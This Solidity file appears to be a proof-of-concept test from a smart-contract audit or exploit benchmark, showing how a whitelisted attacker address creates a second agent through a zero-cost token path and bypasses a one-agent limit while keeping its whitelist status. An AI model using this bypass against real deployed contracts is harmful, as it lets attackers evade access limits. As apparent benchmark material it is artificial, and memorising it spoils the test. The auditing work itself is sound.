// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_96_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        // Admin setup: whitelist attacker and configure zero-cost payment token
        blueprint.addWhitelistAddress(attacker);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        // First agent creation by whitelisted attacker via token path (cost 0)
        bytes32 projectId1 = keccak256("project1");
        vm.prank(attacker);
        blueprint.createAgentWithToken(
            projectId1, "proposal1", address(0), "server1", address(mockToken)
        );

        // Second agent creation should be forbidden for whitelisted user (one-agent limit)
        bytes32 projectId2 = keccak256("project2");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithToken.selector,
            projectId2, "proposal2", address(0), "server2", address(mockToken)
        );
        bool ok = _bypass("whitelistedBypassViaToken", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Whitelist status must still be Issued (1), not Pickup (2)
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 1, "whitelist status changed");
    }
}
